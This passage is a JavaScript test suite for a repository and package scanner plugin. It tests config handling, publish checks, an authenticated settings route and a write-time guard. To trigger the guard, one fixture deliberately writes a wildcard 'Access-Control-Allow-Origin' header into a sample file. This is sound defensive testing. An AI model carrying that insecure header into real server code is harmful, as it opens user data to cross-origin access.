            assert.equal(cache.schema, 'dsh-open-source-sentinel/cache@1');
            assert.ok(fs.existsSync(path.join(dataDir, 'open-source-sentinel', 'cache.json')));
            const rBad = await service.refresh({ paths: [path.join(plugin, 'missing-dir')] });
            assert.equal(rBad.ok, false);
            assert.ok(rBad.errors.length > 0);

            const cfgTool = fake.tools.get('sentinel_config');
            const list = await cfgTool.execute({ action: 'list' });
            assert.equal(list.ok, true);
            assert.ok(list.keys.length === 16);
            const badSet = await cfgTool.execute({ action: 'set', key: 'maxDepth', value: 999 });
            assert.equal(badSet.ok, false);
            const badKey = await cfgTool.execute({ action: 'set', key: 'nope', value: 1 });
            assert.equal(badKey.ok, false);
            const goodSet = await cfgTool.execute({ action: 'set', key: 'noticeChannel', value: 'user' });
            assert.equal(goodSet.ok, true);
            assert.equal(goodSet.key.value, 'user');
            assert.equal(goodSet.key.source, 'plugin');
            assert.ok(fs.existsSync(path.join(dataDir, 'open-source-sentinel', 'config.json')));
            assertJsonSafe(list, 'config');

            const disabledHome = tempDir();
            process.env.DSH_HOME = disabledHome;
            const disabledFake = makeFakeCtx();
            apply(disabledFake.ctx, { enabled: false });
            const disabledTool = disabledFake.tools.get('sentinel_scan');
            const disabled = await disabledTool.execute({ path: plugin });
            assert.equal(disabled.ok, false);
            assert.equal(disabled.code, 'E_DISABLED');
            const disabledService = disabledFake.provided.get('openSourceSentinel');
            const disabledRefresh = await disabledService.refresh({ paths: [plugin] });
            assert.equal(disabledRefresh.ok, false);
            assert.ok(disabledRefresh.errors.length > 0);
            assert.equal(disabledService.scanRepository(plugin).code, 'E_DISABLED');
            assert.equal(disabledService.checkPackage(plugin).code, 'E_DISABLED');
            assert.equal(fs.existsSync(path.join(disabledHome, 'open-source-sentinel', 'cache.json')), false);
        } finally {
            process.chdir(oldCwd);
            if (oldHome === undefined) delete process.env.DSH_HOME; else process.env.DSH_HOME = oldHome;
        }
    });

    await test('this package passes its own publish check', () => {
        const pkgDir = path.resolve(here, '..');
        const report = checkPackage(pkgDir, { includeStatic: true });
        assert.equal(report.release.ready, true, JSON.stringify(report.findings));
        assert.equal(report.license.effective, 'MIT');
        assert.equal(report.adaptation.patchNameMatches, true);
        assert.equal(report.staticFindings.length, 0, JSON.stringify(report.staticFindings));
        assert.equal(report.findings.filter((f) => !String(f.ruleId).startsWith('local-')).length, 0, JSON.stringify(report.findings.filter((f) => !String(f.ruleId).startsWith('local-'))));
    });

    await test('nested config in bundle patch parses and report paths stay normalized', () => {
        const repo = tempDir();
        const patchText = "- insert:\n    - id: sample\n      name: 'dsh-nested'\n      config:\n        enabled: true\n        nested:\n          value: 1\n";
        makePlugin(repo, { name: 'dsh-nested', patchText });
        const report = scanRepository(repo, { includeStatic: false });
        assert.equal(report.plugins[0].adaptation.patchValid, true, JSON.stringify(report.plugins[0].adaptation));
        assert.equal(report.plugins[0].adaptation.patchNameMatches, true);
        for (const f of report.findings) assert.ok(!String(f.file).includes('/./'), 'normalized path: ' + f.file);
    });

    await test('session workspace resolves relative scan paths and write-hook roots', async () => {
        const ws = tempDir();
        makePlugin(ws, { name: 'dsh-ws' });
        const fake = makeFakeCtx();
        fake.ctx.get = (name) => (name === 'workingDirectory' ? { get: (session) => (session && session.id === 's1' ? ws : undefined) } : undefined);
        apply(fake.ctx, { checkTimeoutMs: 1000 });
        const agent = { session: { id: 's1', header: { cwd: ws }, append() {} } };
        const scan = await fake.tools.get('sentinel_scan').execute({ path: '.' }, { agent });
        assert.equal(scan.ok, true, JSON.stringify(scan));
        assert.equal(scan.repositoryType, 'single-plugin');
        const publish = await fake.tools.get('sentinel_publish_check').execute({ path: '.' }, { agent });
        assert.equal(publish.release.ready, true, JSON.stringify(publish.findings));
        const fallback = workspaceDirFor({ get: () => undefined }, { session: { header: { cwd: ws } } });
        assert.equal(path.resolve(fallback), path.resolve(ws));

        writeFile(path.join(ws, 'src', 'bad.js'), "res.setHeader('Access-Control-Allow-Origin', '*');\n");
        const fake2 = makeFakeCtx();
        fake2.ctx.get = (name) => (name === 'workingDirectory' ? { get: () => ws } : undefined);
        apply(fake2.ctx, { checkTimeoutMs: 1000 });
        const events = [];
        const agent2 = { session: { id: 's2', header: { cwd: ws }, append(type, data) { events.push({ type, data }); } } };
        fake2.guards[0]({ name: 'write', arguments: { file_path: 'src/bad.js' }, agent: agent2 });
        await fake2.handlers.get('agent/request')({ agent: agent2, turn: 1, step: 1 }, () => {});
        assert.equal(events.filter((e) => e.type === 'developer/message').length, 1, JSON.stringify(events));
    });

    await test('settings HTTP route reads, validates and persists configuration', async () => {
        const dataDir = tempDir();
        const oldHome = process.env.DSH_HOME;
        process.env.DSH_HOME = dataDir;
        try {
            const fake = makeFakeCtx();
            apply(fake.ctx, {});
            const route = fake.routes.find((item) => item.path === '/api/open-source-sentinel/config');
            assert.ok(route, 'config route registered');
            assert.equal(route.kind, 'exact');
            assert.equal(route.auth, 'required', 'config route requires host authentication');
            const call = (method, body) => new Promise((resolve, reject) => {
                const req = Readable.from(body === undefined ? [] : [Buffer.from(JSON.stringify(body))]);
                req.method = method;
                req.url = '/api/open-source-sentinel/config';
                let status = 0;
                const res = {
                    writeHead(code) { status = code; },
                    end(text) { try { resolve({ status, body: JSON.parse(String(text || '{}')) }); } catch (error) { reject(error); } },
                };
                try { route.handler(req, res); } catch (error) { reject(error); }
            });
            const get = await call('GET');
            assert.equal(get.status, 200);
            assert.equal(get.body.ok, true);
            assert.equal(get.body.values.noticeChannel, 'context');
            assert.equal(get.body.fields.length, 16);
            assert.equal(get.body.fields.find((item) => item.key === 'noticeChannel').labelZh, '提示通道');
            const saved = await call('POST', { noticeChannel: 'user', maxFiles: 123 });
            assert.equal(saved.status, 200, JSON.stringify(saved.body));
            assert.equal(saved.body.values.noticeChannel, 'user');
            assert.equal(saved.body.values.maxFiles, 123);
            const stored = JSON.parse(fs.readFileSync(path.join(dataDir, 'open-source-sentinel', 'config.json'), 'utf8'));
            assert.equal(stored.noticeChannel, 'user');
            assert.equal(stored.maxFiles, 123);
            const viaTool = await fake.tools.get('sentinel_config').execute({ action: 'get', key: 'noticeChannel' });
            assert.equal(viaTool.key.value, 'user');
            const unknown = await call('POST', { noSuchKey: true });
            assert.equal(unknown.status, 400);
            assert.equal(unknown.body.ok, false);
            const badValue = await call('POST', { noticeChannel: 'bogus' });
            assert.equal(badValue.status, 400);
            const badRange = await call('POST', { maxFiles: 99999 });
            assert.equal(badRange.status, 400);
            const afterBad = await call('GET');
            assert.equal(afterBad.body.values.noticeChannel, 'user');
            assert.equal(afterBad.body.values.maxFiles, 123);
            const notAllowed = await call('PUT');
            assert.equal(notAllowed.status, 405);
        } finally {
            if (oldHome === undefined) delete process.env.DSH_HOME; else process.env.DSH_HOME = oldHome;
        }
    });
    await test('path extraction covers patch payloads and notification formatting truncates safely', () => {
        const paths = extractWrittenPaths('apply_patch', { patch: '*** Update File: src/a.js\n@@\n*** Add File: src/b.js\n' });
        assert.deepEqual(paths, ['src/a.js', 'src/b.js']);
        assert.deepEqual(extractWrittenPaths('copy_block', { src: 'a.js', dst: 'b.js' }), ['a.js', 'b.js']);
        const root = tempDir();
        const inside = path.join(root, '..foo.js');
        assert.equal(isInside(root, inside), true, '..foo.js is inside');
        assert.equal(isInside(root, path.join(root, '..', 'escape.js')), false, 'parent escape is rejected');
        const notice = formatNotice([{ ruleId: 'x', severity: 'warn', line: 3, message: 'bad\nline {x}', file: 'src/a.js' }]);
        assert.match(notice, /\[open-source-sentinel\]/);
        assert.ok(!notice.includes('\nbad'));
    });
} finally {
    for (const dir of tmpRoots) {
        try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* best effort */ }
    }
    process.chdir(here);
}

if (failures.length > 0) {
    for (const line of failures) process.stdout.write('FAIL ' + line + '\n');
}
process.stdout.write('RESULT open-source-sentinel: pass=' + pass + ' fail=' + fail + '\n');
process.exitCode = fail === 0 ? 0 : 1;
